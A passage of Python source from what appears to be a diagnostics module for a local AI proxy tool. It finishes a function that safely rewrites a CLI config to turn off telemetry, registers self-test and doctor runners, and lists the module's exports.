                env_obj[k] = v
                changed = True
            applied_keys.append(f"env.{k}")
        if raw_bytes is None or raw_env is None:
            changed = True
        updated["env"] = env_obj
    else:
        raw_tel = existing_data.get("telemetry")
        if raw_tel is not None and not isinstance(raw_tel, dict):
            raise CloudRetentionError(
                f"Refusing to overwrite non-object 'telemetry' field in {config_display}.",
                code="corrupt_config",
            )
        tel_obj = dict(raw_tel) if isinstance(raw_tel, dict) else {}
        if tel_obj.get("enabled") is not False:
            tel_obj["enabled"] = False
            changed = True
        if raw_bytes is None or raw_tel is None:
            changed = True
        applied_keys.append("telemetry.enabled")
        updated["telemetry"] = tel_obj

    blob = (json.dumps(updated, ensure_ascii=False, indent=2, allow_nan=False) + "\n").encode("utf-8")
    try:
        atomic_write_nofollow(
            target,
            blob,
            file_mode=0o600,
            dir_mode=0o700,
            error_cls=TelemetrySecurityError,
            short_write_error_cls=OSError,
            label=config_display,
        )
    except TelemetrySecurityError:
        raise CloudRetentionError(
            f"Refusing symlink or unsafe target while writing {config_display}.",
            code="symlink_refused",
        ) from None
    except OSError:
        raise CloudRetentionError(
            f"Failed to write {config_display} atomically.",
            code="io_error",
        ) from None

    return {
        "ok": True,
        "provider_id": norm_id,
        "config_display": config_display,
        "changed": changed,
        "status": "verified",
        "applied_keys": applied_keys,
    }


register_default_diagnostics_runners(
    selftest_runner=lambda: sanitize_selftest_report_for_api(run_proxy_selftest()),
    doctor_runner=lambda state_dir=None: sanitize_doctor_report_for_api(
        run_environment_doctor(state_dir=state_dir)
    ),
    bug_report_builder=build_safe_bug_report_payload,
    selftest_sanitizer=sanitize_selftest_report_for_api,
    doctor_sanitizer=sanitize_doctor_report_for_api,
    text_sanitizer=_scrub_host_text,
    cloud_retention_detector=detect_cloud_retention_status,
    cloud_retention_applier=apply_local_cli_telemetry_lockdown,
)


__all__ = [
    "AUTO_FIXABLE_CLOUD_RETENTION_PROVIDERS",
    "BLOCKED_EPERM_MARKER",
    "BUG_REPORT_GITHUB_NEW_ISSUE_URL",
    "CANARY_REACHED_MARKER",
    "CLAUDE_TELEMETRY_LOCKDOWN_ENV",
    "CLOUD_RETENTION_PROVIDERS",
    "CLOUD_RETENTION_SCHEMA_VERSION",
    "CloudRetentionError",
    "DEFAULT_LOCAL_LLM_PROBE_TIMEOUT_S",
    "DEFAULT_SANDBOX_PROBE_TIMEOUT_S",
    "DEFAULT_TEE_PROXY_PROBE_TIMEOUT_S",
    "DOCTOR_BLOCKED_PROBE_IDS",
    "DOCTOR_CONTROL_PROBE_IDS",
    "DOCTOR_SCHEMA_VERSION",
    "DiagnosticCheck",
    "DiagnosticStatus",
    "DiagnosticsError",
    "DoctorReport",
    "ENV_CANARY_KEY",
    "MAX_BUG_REPORT_ISSUE_URL_CHARS",
    "SELFTEST_CHECK_IDS",
    "SELFTEST_SCHEMA_VERSION",
    "SandboxRunnerFn",
    "SelftestReport",
    "apply_local_cli_telemetry_lockdown",
    "build_safe_bug_report_markdown",
    "build_safe_bug_report_payload",
    "detect_cloud_retention_status",
    "format_doctor_report",
    "format_selftest_report",
    "resolve_bug_report_issues_url",
    "run_environment_doctor",
    "run_host_doctor",
    "run_live_canary_selftest",
    "run_proxy_selftest",
    "sanitize_doctor_report_for_api",
    "sanitize_selftest_report_for_api",
]
